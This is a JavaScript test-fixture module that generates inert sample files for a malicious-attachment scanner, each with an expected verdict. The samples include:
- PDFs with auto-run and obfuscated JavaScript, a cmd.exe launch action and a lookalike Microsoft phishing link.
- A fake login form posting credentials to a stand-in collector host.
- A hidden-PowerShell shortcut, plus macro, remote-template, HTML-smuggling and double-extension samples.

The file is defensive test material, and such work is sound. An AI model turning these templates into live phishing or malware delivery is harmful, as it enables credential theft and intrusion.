// Hand-built, INERT sample files for the file analyzer. They only carry the byte patterns
// the scanner looks for; none of them is runnable or contains a working payload.

const enc = new TextEncoder();
const bytes = (x) => (typeof x === 'string' ? enc.encode(x) : x);
const latin1Bytes = (s) => Uint8Array.from(s, (c) => c.charCodeAt(0) & 0xff);
const utf16le = (s) => { const b = new Uint8Array(s.length * 2); for (let i = 0; i < s.length; i++) { b[2 * i] = s.charCodeAt(i) & 0xff; b[2 * i + 1] = s.charCodeAt(i) >> 8; } return b; };
function concat(parts) {
  const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  let o = 0;
  for (const p of parts) { out.set(p, o); o += p.length; }
  return out;
}

const CRC_TABLE = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0; });
export function crc32(b) { let c = 0xffffffff; for (const x of b) c = CRC_TABLE[(c ^ x) & 0xff] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; }

// Store-method (uncompressed) ZIP writer with correct CRC32 and central directory.
export function makeZip(entries) {
  const local = [], central = [];
  let offset = 0;
  for (const { name, data, encrypted } of entries) {
    const nb = enc.encode(name), db = bytes(data), crc = crc32(db);
    const flags = (encrypted ? 1 : 0) | 0x800;
    const lh = new DataView(new ArrayBuffer(30));
    lh.setUint32(0, 0x04034b50, true); lh.setUint16(4, 20, true); lh.setUint16(6, flags, true); lh.setUint16(8, 0, true);
    lh.setUint32(14, crc, true); lh.setUint32(18, db.length, true); lh.setUint32(22, db.length, true); lh.setUint16(26, nb.length, true);
    const ch = new DataView(new ArrayBuffer(46));
    ch.setUint32(0, 0x02014b50, true); ch.setUint16(4, 20, true); ch.setUint16(6, 20, true); ch.setUint16(8, flags, true);
    ch.setUint32(16, crc, true); ch.setUint32(20, db.length, true); ch.setUint32(24, db.length, true); ch.setUint16(28, nb.length, true);
    ch.setUint32(42, offset, true);
    local.push(new Uint8Array(lh.buffer), nb, db);
    central.push(new Uint8Array(ch.buffer), nb);
    offset += 30 + nb.length + db.length;
  }
  const cd = concat(central);
  const eocd = new DataView(new ArrayBuffer(22));
  eocd.setUint32(0, 0x06054b50, true); eocd.setUint16(8, entries.length, true); eocd.setUint16(10, entries.length, true);
  eocd.setUint32(12, cd.length, true); eocd.setUint32(16, offset, true);
  return concat([...local, cd, new Uint8Array(eocd.buffer)]);
}

// Minimal PDF writer. objects: array of strings (object body) or { dict, stream: Uint8Array|string }.
// Object numbers start at 1; object 1 should be the catalog.
export function makePdf(objects) {
  const parts = [latin1Bytes('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n')];
  const offsets = [];
  let len = parts[0].length;
  const push = (b) => { parts.push(b); len += b.length; };
  objects.forEach((o, i) => {
    offsets.push(len);
    if (typeof o === 'string') push(latin1Bytes(`${i + 1} 0 obj\n${o}\nendobj\n`));
    else {
      const s = typeof o.stream === 'string' ? latin1Bytes(o.stream) : o.stream;
      push(latin1Bytes(`${i + 1} 0 obj\n<< ${o.dict} /Length ${s.length} >>\nstream\n`));
      push(s);
      push(latin1Bytes('\nendstream\nendobj\n'));
    }
  });
  const xref = len;
  let x = `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  for (const off of offsets) x += `${String(off).padStart(10, '0')} 00000 n \n`;
  push(latin1Bytes(`${x}trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`));
  return concat(parts);
}

async function deflate(data) {
  const cs = new CompressionStream('deflate');
  const out = new Response(new Blob([bytes(data)]).stream().pipeThrough(cs));
  return new Uint8Array(await out.arrayBuffer());
}

const PAGE_OBJS = (extra = '') => [
  '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
  `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R ${extra}>>`,
  { dict: '', stream: 'BT /F1 12 Tf 72 720 Td (Quarterly report) Tj ET' },
];

export const cleanPdf = () => makePdf(['<< /Type /Catalog /Pages 2 0 R >>', ...PAGE_OBJS()]);

export const pdfOpenActionJs = () => makePdf([
  '<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>', ...PAGE_OBJS(),
  "<< /Type /Action /S /JavaScript /JS (app.alert\\('test'\\)) >>",
]);

// The action object lives inside a Flate-compressed object stream and its names are #-escaped.
export async function pdfObfuscatedJs() {
  const inner = "<< /Type /Action /S /J#61vaScript /J#53 (app.alert\\(1\\)) >>";
  const header = '6 0 ';
  const objstm = await deflate(header + inner);
  return makePdf([
    '<< /Type /Catalog /Pages 2 0 R /Open#41ction 6 0 R >>', ...PAGE_OBJS(),
    { dict: `/Type /ObjStm /N 1 /First ${header.length} /Filter /FlateDecode`, stream: objstm },
  ]);
}

export function pdfWithLink(url = 'https://login.micros0ft-verify.example/auth') {
  const esc = url.replace(/[\\()]/g, (c) => '\\' + c);
  return makePdf([
    '<< /Type /Catalog /Pages 2 0 R >>', ...PAGE_OBJS('/Annots [5 0 R] '),
    `<< /Type /Annot /Subtype /Link /Rect [72 600 300 620] /A << /S /URI /URI (${esc}) >> >>`,
  ]);
}

export const pdfLaunch = () => makePdf([
  '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Launch /Win << /F (cmd.exe) /P (/c echo test) >> >> >>', ...PAGE_OBJS(),
]);

// "MZ" stub + PE signature + minimal COFF/optional header with an empty certificate table. Not runnable.
export function fakeExe() {
  const b = new Uint8Array(1024);
  const v = new DataView(b.buffer);
  b[0] = 0x4d; b[1] = 0x5a;
  v.setUint32(0x3c, 0x80, true);
  b.set(latin1Bytes('This program cannot be run in DOS mode.'), 0x4e);
  b.set([0x50, 0x45, 0, 0], 0x80);
  v.setUint16(0x84, 0x14c, true); // i386
  v.setUint16(0x86, 0, true); // zero sections
  v.setUint16(0x94, 224, true); // SizeOfOptionalHeader
  v.setUint16(0x98, 0x10b, true); // PE32 magic
  v.setUint32(0x98 + 92, 16, true); // NumberOfRvaAndSizes
  return b;
}

const CT = '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>';
const ROOT_RELS = '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>';
const DOC_XML = '<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Quarterly numbers attached.</w:t></w:r></w:p></w:body></w:document>';
const DOC_RELS = '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://www.example.com/q4" TargetMode="External"/></Relationships>';
const docxEntries = () => [
  { name: '[Content_Types].xml', data: CT }, { name: '_rels/.rels', data: ROOT_RELS },
  { name: 'word/document.xml', data: DOC_XML }, { name: 'word/_rels/document.xml.rels', data: DOC_RELS },
];

export const cleanDocx = () => makeZip(docxEntries());

// vbaProject.bin here is plain filler text (not a real VBA project) carrying the trigger words.
export const docmWithMacros = () => makeZip([
  ...docxEntries(),
  { name: 'word/vbaProject.bin', data: 'Attribute VB_Name = "ThisDocument"\nSub Document_Open()\n  \' inert sample: Shell keyword only\nEnd Sub\n' },
]);

export const docxRemoteTemplate = () => makeZip([
  ...docxEntries(),
  { name: 'word/settings.xml', data: '<?xml version="1.0"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:attachedTemplate r:id="rId1"/></w:settings>' },
  { name: 'word/_rels/settings.xml.rels', data: '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://templates.example.test/t.dotm" TargetMode="External"/></Relationships>' },
]);

export const encryptedZip = () => makeZip([
  { name: 'Payroll_Q4.xlsx', data: Uint8Array.from({ length: 256 }, (_, i) => (i * 37) & 0xff), encrypted: true },
]);

export const zipWithExe = () => makeZip([
  { name: 'README.txt', data: 'Please open the invoice.' },
  { name: 'Invoice_2026.pdf.exe', data: fakeExe() },
]);

export const htmlSmuggling = () => bytes(`<!DOCTYPE html><html><body><p>Loading secure document...</p>
<script>
  var data = atob("SGVsbG8sIHRoaXMgaXMgYW4gaW5lcnQgdGVzdC4=");
  var blob = new Blob([data], { type: "text/plain" });
  var a = document.createElement("a");
  a.href = URL.createObjectURL(blob);
  a.download = "notes.txt"; // never clicked: inert sample
</script></body></html>`);

export const htmlLoginForm = () => bytes(`<!DOCTYPE html><html><head><title>Sign in to your account</title></head><body>
<form action="https://collector.example.test/post" method="post">
  <input type="email" name="login" placeholder="Email">
  <input type="password" name="passwd" placeholder="Password">
  <button>Sign in</button>
</form></body></html>`);

// "4571756174696f6e2e33" is hex for "Equation.3"; the rest of objdata is zero filler.
export const rtfEquation = () => bytes('{\\rtf1\\ansi{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}\\objw380\\objh260{\\*\\objdata 01050000020000000b0000004571756174696f6e2e3300000000000000000000' + '0'.repeat(64) + '}}}');

// ShellLinkHeader (0x4C bytes, LinkCLSID 00021401-0000-0000-C000-000000000046) followed by a
// UTF-16LE argument string. No LinkTargetIDList, so it doesn't resolve to anything.
export function lnkPowershell() {
  const h = new Uint8Array(0x4c);
  h.set([0x4c, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xc0, 0, 0, 0, 0, 0, 0, 0x46]);
  h[0x14] = 0x20; // HasArguments
  const args = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -w hidden -c Write-Output test';
  const len = new Uint8Array([args.length & 0xff, args.length >> 8]);
  return concat([h, len, utf16le(args), new Uint8Array(4)]);
}

// Valid 1x1 PNG.
export function pngImage() {
  const chunk = (type, data) => {
    const t = latin1Bytes(type), l = new DataView(new ArrayBuffer(4)), c = new DataView(new ArrayBuffer(4));
    l.setUint32(0, data.length); c.setUint32(0, crc32(concat([t, data])));
    return concat([new Uint8Array(l.buffer), t, data, new Uint8Array(c.buffer)]);
  };
  const ihdr = new Uint8Array([0, 0, 0, 1, 0, 0, 0, 1, 8, 6, 0, 0, 0]);
  // zlib stream of one scanline (filter 0 + RGBA), stored block.
  const idat = new Uint8Array([0x78, 0x01, 0x01, 0x05, 0x00, 0xfa, 0xff, 0, 0xff, 0, 0, 0xff, 0x05, 0x00, 0x01, 0xff]);
  return concat([new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), chunk('IHDR', ihdr), chunk('IDAT', idat), chunk('IEND', new Uint8Array(0))]);
}

export const SAMPLES = [
  { file: 'Quarterly_Report_2026.pdf', make: cleanPdf, expect: 'clean' },
  { file: 'Invoice_8841.pdf', make: pdfOpenActionJs, expect: 'danger' },
  { file: 'DocuSign_Agreement.pdf', make: pdfObfuscatedJs, expect: 'danger' },
  { file: 'Payment_Advice.pdf', make: () => pdfWithLink('https://login.microsoftonline.com.secure-auth.xyz/common/oauth2'), expect: 'danger' },
  { file: 'Shipping_Label.pdf', make: pdfLaunch, expect: 'danger' },
  { file: 'Invoice_2026.pdf.exe', make: fakeExe, expect: 'danger' },
  { file: 'scan.pdf', make: fakeExe, expect: 'danger' },
  { file: 'Meeting_Notes.docx', make: cleanDocx, expect: 'clean' },
  { file: 'Q4-report.docm', make: docmWithMacros, expect: 'danger' },
  { file: 'Salary_Review.docx', make: docxRemoteTemplate, expect: 'caution' },
  { file: 'Payroll_Q4.zip', make: encryptedZip, expect: 'caution' },
  { file: 'Invoice_Archive.zip', make: zipWithExe, expect: 'danger' },
  { file: 'Secure_Message.html', make: htmlSmuggling, expect: 'danger' },
  { file: 'Microsoft_365_Voicemail.htm', make: htmlLoginForm, expect: 'danger' },
  { file: 'Purchase_Order.doc', make: rtfEquation, expect: 'danger' },
  { file: 'Invoice.pdf.lnk', make: lnkPowershell, expect: 'danger' },
  { file: 'team-photo.png', make: pngImage, expect: 'clean' },
];
